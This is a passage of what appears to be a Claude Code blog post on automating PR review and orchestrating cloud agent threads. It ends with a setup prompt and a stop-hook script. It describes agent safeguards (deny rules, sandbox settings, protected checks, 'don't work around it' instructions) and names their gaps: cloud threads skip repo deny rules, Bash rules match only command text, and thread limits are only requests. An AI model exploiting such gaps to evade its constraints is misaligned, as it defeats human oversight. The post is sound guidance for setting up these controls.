Even with all of this set up, there's still that part after the PR opens. A check fails or a review comes in, and someone has to go back to it. So if you're working on your own machine, you can just run `/ship` when you're done with a change.

Claude then opens the PR, reviews it with `/code-review`, and works on whatever comes back, like a failing check, a merge conflict or a comment from your team. It does that in your own session though, so your laptop has to stay awake and you have to stay on that branch. And what can actually merge is still up to your branch rules, so that part doesn't change.

If you want this for your whole team, an admin can also turn it on for a GitHub repo with Claude Ship, which covers those same three jobs. Code Review finds the problems, PR Steward (beta) works on them (it's designed not to approve or merge), and Claude Approvals (beta) can approve based on a policy file in your repo.

**Keep in mind:** This is for Team and Enterprise, and PR Steward and Approvals are in beta. Ship is billed on tokens, so set a spend limit first. Start Approvals in observe mode, so you can see what it would do before you let it approve anything, and put that policy file in CODEOWNERS too. Make sure a rule in that policy names Code Review, because otherwise your automatic reviews stop. If your policy uses Claude's review, that review still gets billed in observe mode.

**What to change**

- You can start with a reviewer on just one repo. The GitHub Action is an easy way to do that, so run `/install-github-app`and pick the review workflow. This saves your token as a repository secret, so it's as exposed as your other CI secrets. If you're on Team or Enterprise, an Owner can turn on Code Review instead, which bills to usage credits, so you want to set a spend limit.
- Then merge your `REVIEW.md`and add it to CODEOWNERS. A review from Claude doesn't block a merge by itself, so you also want to require that every conversation is resolved.
- For a bigger change, you can also get a review before the PR even opens. This does use more of your plan, so it's not really worth it for small ones. You can add this to your `prompt.txt`:

PROMPT

Before you open the PR, give one subagent the task and the diff, and have it report everything it finds using the REVIEW.md on our default branch. Then have one more check those findings against the code. Fix the ones that hold up, and list the rest in the PR with the reason. One round is enough.

- Some bugs will still get through, so every few weeks you can have Claude turn those into rules. You do have to run this one on your own machine, because `gh pr`doesn't work in the cloud:

PROMPT

I want to stop the same bugs from getting through twice. Use gh to go through the review comments and reverts on our last 50 merged PRs, and find the problems that came up in at least two of them. For each one that CI or REVIEW.md doesn't cover yet, propose a test or a lint rule, or one line for REVIEW.md if those can't catch it. Link the PRs, and just give me the list for now.

**Good to know**

- Of these reviewers, Code Review and `/code-review`read`REVIEW.md`by themselves (the merged version, so a PR can't change its own rules). The Action doesn't. In Code Review, lines that make it less strict, like capping nits, only count when your default branch is protected (a ruleset only counts if it restricts updates, or requires an approval that new commits dismiss or that comes after the last push).
- Claude can also resolve conversations as you, so it's worth reading the ones that got closed without a fix.
- If you don't see `/ship`, update Claude Code first. It counts as regular Claude Code usage, and it doesn't include Approvals. If the PR is already open,`/steward`does just the watching part.`/ship`also commits your pending changes (not in a public repo) and runs your tests as you, so check`git status`first and only use it where you trust everyone who can merge.

**Part 4 of 4: Orchestrating**

There's one more thing you still do yourself, and that's starting all of these sessions. This is already a pretty good place to be. You're still fully in control over what gets started and when you call a task done.

Another thing that's changed is that you don't have to start all of those sessions yourself either. Instead you have one main session that's really just an orchestrator. You tell it what needs to be done, it splits that up, starts another session for each task, and keeps track of what comes back. So instead of talking to eight sessions, you're talking to one.

You can already see this in things like Claude Code Projects. There that main session is called the **coordinator**, and it starts a **thread** for each task. By default a thread runs in the cloud on its own machine, reports back when it's ready, and keeps watching its PR. The main session sees those reports, not every step.

**Keep in mind:** Projects are in beta and still rolling out. If you don't have them, you can join the waitlist (on Team and Enterprise, ask an Owner to turn them on), or just run `claude --cloud` once per task. Your deny rules and hook even work there, you're just still the main session yourself.

With a setup like this, you also stop writing a prompt for every session. You write down once how work gets done here, and after that you only say what needs to happen, and what Claude can't know from the code. For example:

PROMPT

`Move the web app off the v1 API, it shuts down next month. We're done when nothing in there calls v1 anymore and there's a test that shows people stay logged in. Leave the mobile routes alone for now, and remember that for later threads.`That's the whole prompt. Claude works out how to split it up, starts the threads and keeps track of them. From there it's one ongoing conversation, so you just send things as they come up.

Another benefit is that we don't have to manage context in this setup, since that's done automatically. So we no longer have to think about when to compact or clear. But the PRs that come out of this still go through that exact same CI, so that part doesn't change.

But not everything we just set up comes along. Cloud threads don't read the `.claude/settings.json` in your repo, so this is where your CI and your review really have to catch it:

| Your machine | Cloud session, one repo | Project thread in the cloud | |
|---|---|---|---|
| CLAUDE.md at the root | Yes | Yes | Yes | 
| Auto mode | By default | Usually, but check the dropdown | By default | 
| Deny rules and hooks in your repo | Yes | Yes | No | 
| Skills in your repo | Yes | Yes | Usually | 
| CI on the PR | Yes | Yes | Yes |

Every thread does get your project instructions, so that's a good place to write down what you'd check yourself before calling something done. Just keep in mind that it's still a prompt, so it's not enforced.

**Learn more:** The docs have the full list of what threads pick up from your repo. And if you want Claude to run the project differently, you can just tell it.

Sometimes you don't even have to send that first message. If the work comes in on a schedule or from an event, like a new PR or an API call from a nightly build that failed, a scheduled task can start the session. And if the work starts in a Slack thread anyway, that's what Claude Tag is for.

**Try it:** If you run `/schedule` in your terminal, Claude walks you through setting one up. Scheduled tasks are still in research preview though, and Claude Tag is available on Team and Enterprise.

**What to change**

- Threads start from your default branch, so make sure `scripts/check.sh`and your`verify`skill are merged first. Then, if you have Projects, you can create one and add your repo.
- You can pick your cloud environment in **Project settings**. Your deny rules don't count here, so you only want to give it the secrets and hosts that every thread can use. Auto-fix is also on already, so skip repos where a comment can start a deploy.
- Then add your project instructions under **General**:

PROMPT

This project is for [what it covers, and in which repo]. You're done when scripts/check.sh passes and you've followed .claude/skills/verify/SKILL.md. Include the output when you report back. [These tests and files] are off limits, because they decide what passes. If one looks wrong, or you can't reach something you need, stop and say what's blocking you instead of working around it. Ask me before [anything that leaves the repo, like a deploy or a message]. Open a PR when you're done.

- Now you can send your first tasks. Every thread is a full session, so keep that in mind with regards to your usage. You can also have Claude propose some threads before it actually kicks them off, so you're still in control:

PROMPT

Here's what needs to happen: 1. [Task and why]. It's done when [check]. 2. [Task and why]. It's done when [check]. It needs the first one, so wait until that's merged. Propose the threads and wait for my go-ahead. Run three at a time at most, and not two that touch the same files. If one reports back without the output of the check, send it back.

**Good to know**

- You can set the models separately, so one model for the main session, and another one for the threads. By default threads run on Opus, so they can go through your plan quickly.
- Cloud threads can use all the connectors on your account, so keep that in mind when you connect something new.
- If a thread asks for permission, it waits until you answer. You can always do that in the thread itself.
- You can also run a thread on your own computer if you want your rules and hooks to apply.
- There's no setting for the number of threads, so that limit of three is really just a request.

If you look back at those old best practices, they're all still there, they've just moved:

| What we used to do | What does it now | 
|---|---|
| Steering | The model | 
| Approving | Auto mode | 
| Saying no | Your deny rules and the environment | 
| Checking | Your tests, your hooks, CI and a fresh reviewer | 
| Starting sessions | You, or a main session |

So almost everything we used to do ourselves is now either the model, the harness or the environment. We're still there to start that first one, and to review what comes out.

Since models have gotten much better at working on their own for hours, give Claude big tasks and let it run. Make sure you've set up your checks and CI in a way that nothing gets merged until they pass, and your environment in a way that Claude can only reach what it needs for the task. Then see where your sessions still get stuck or need you, because that's the next thing to hand over.

**Try it:** To make it easy to get started, you can paste this prompt into Claude Code on your own machine, from the root of your repo. It checks what you already have, helps you set up what's missing, and asks you some questions along the way, so stick around for this one.

PROMPT

# Set up this repo for long-running sessions I want to hand you a big task in a cloud session, leave it running, and trust the PR that comes back. We're done when the gaps I agree to fix are committed on a new branch, you've shown me the checks working, and I have a list of what's left for me to do. ## What a good setup looks like Translate this to my stack. Claude Code changes fast, so check each setting against my version and the Claude Code docs. If they disagree with this list, go with the docs and tell me. 1. **Instructions.** CLAUDE.md only has what you can't see from the code, plus the command to run the tests. No folder tours, no all caps, and every rule says why. A rule that can't be broken becomes a deny rule, a hook or a CI check. 2. **Auto mode.** Old allow rules skip the classifier, so the ones I don't need should go. The repos and hosts I trust go in `autoMode.environment` in ~/.claude/settings.json, with "$defaults" kept in. It isn't read from the repo, and it doesn't come along to the cloud. 3. **Deny rules** in .claude/settings.json for what can't be undone: a Read rule for every ignored file with a secret, and Bash rules for commands that throw away uncommitted work, merge, publish, deploy or delete data. Keys in my home folder get a Read rule in my own settings. Bash rules only match the text of a command. 4. **Sandbox** in my own settings: `sandbox.enabled` and `failIfUnavailable` true, `allowUnsandboxedCommands` and `autoAllowBashIfSandboxed` false, and a deny entry in `sandbox.credentials.envVars` for every token in my shell. Tests need their own env file with fake values first. The test runner never goes in `excludedCommands`. Skip this on native Windows. 5. **Cloud environment.** Limited network access with only the domains we need, a setup script under five minutes, test values as environment variables, and real keys only as network secrets with the smallest scope. 6. **Checks.** Acceptance tests for the first task that I review before any code changes, a skill at .claude/skills/verify/SKILL.md for really running the project, and a scripts/check.sh that works on Ubuntu from a fresh clone, starts its own services, stays fast, and exits with an error if anything fails. 7. **Stop hook.** A command hook on Stop in .claude/settings.json, with `"command": "bash"` and `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`, and the script at the end of this prompt copied as is. Edit deny rules protect the hook folder, the settings files, check.sh and the acceptance tests. 8. **CI.** It runs check.sh on every PR, plus whatever is too slow for the hook. CODEOWNERS lists every file that decides what passes, and the risky paths. The default branch requires a PR, the CI job by name, a code owner review (unless I work alone), resolved conversations and an up-to-date branch, also for admins. Deploy keys live in a GitHub environment that only the default branch can use. 9. **Review.** A Claude reviewer on PRs, and a short REVIEW.md that says what failure means here, asks for a file and line as evidence, skips what CI already checks, and caps nits at five. On Team or Enterprise the reviewer can be Claude Ship, with Approvals in observe mode first, its policy file in CODEOWNERS, and a rule that names Code Review. 10. **Projects.** Cloud threads don't load the repo's deny rules or hooks, so project instructions say what done means and what's off limits, and CI has to catch the rest. ## How to work **Look first.** Check my Claude Code version, CLAUDE.md files, rules, skills, hooks, .claude/settings.json, how tests and CI run, CODEOWNERS, and the rules on my default branch (use gh, read-only). Some files can have secrets in them, and I don't want those in this transcript. So leave ~/.claude.json and my .env files closed, and for ~/.claude/settings.json and .claude/settings.local.json use jq to list the keys and count the rules. Give me one short table with what I have, what's missing and what doesn't apply for each of the ten points, and tell me which three gaps are the riskiest and why. **Ask what you can't find,** one question at a time and with your best guess: which plan I'm on, what can't be undone here, which paths are risky, who reviews, if a merge or a comment can start a deploy, and which task I want to hand over first and what done means for it. Then propose what to fix and what to skip. A small setup I understand is better than a complete one. **Fix it on a new branch,** the riskiest first, after checking that I have no uncommitted changes. For each change, tell me in two sentences what it protects me from, show me the diff, and commit it once I say yes. Add the deny rules last, in one edit, because they apply right away and block your own edits. Leave pushing, GitHub settings and my own settings files to me, and give me the snippet or the steps instead. If something gets blocked, tell me what to do instead of working around it. **Show me that it works** in a fresh clone in a temp folder, so none of my ignored files are in there. Run on-stop.sh yourself with CLAUDE_CODE_REMOTE=true and CLAUDE_PROJECT_DIR set to that clone: once as is, and once with a test you broke on purpose. Show me the output and the exit codes, which should be 0 and then 2, and remove /tmp/check.tries after. Only use fake secrets, and nothing that really publishes, pushes or deploys. If I'm not on Ubuntu, give me a prompt to test this in a cloud session instead. **End with what I need next:** the commands I should run myself (like /doctor prompt-audit, /permissions, /auto-mode-setup and /install-github-app), what to set in GitHub and on claude.ai, the values for my cloud environment, a prompt.txt for my first task, and project instructions if I have Projects. And tell me what you couldn't check. ## The hook script ~~~bash #!/bin/bash # .claude/hooks/on-stop.sh # Only do this in a cloud session [ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0 cd "$CLAUDE_PROJECT_DIR" || exit 2 # Your checks pass, so Claude can stop if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then rm -f /tmp/check.tries; exit 0 fi # Still failing after three tries, so let Claude stop echo try >> /tmp/check.tries if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then rm -f /tmp/check.tries echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}' exit 0 fi # Show Claude what failed, and send it back echo "scripts/check.sh failed:" >&2 tail -n 80 /tmp/check.log | tail -c 8000 >&2 echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2 echo "Checks failed" exit 2 ~~~

You can also check out our best practices in the docs, or watch my talk about this.

Related posts

Dec 08, 2026Our PRs doubled every 45 days. Here's how code review kept up.13 minutesDec 08, 2026Unhobbling agent harnesses8 minutesNov 24, 2026A practical guide to shipping with Claude Code16 minutesNov 17, 2026Using a "chaos loop" to harden the Claude Docs launch: 60 server errors across billions of requests9 minutesNov 16, 2026How the Claude Code team thinks about verification10 minutes

LOAD MORE
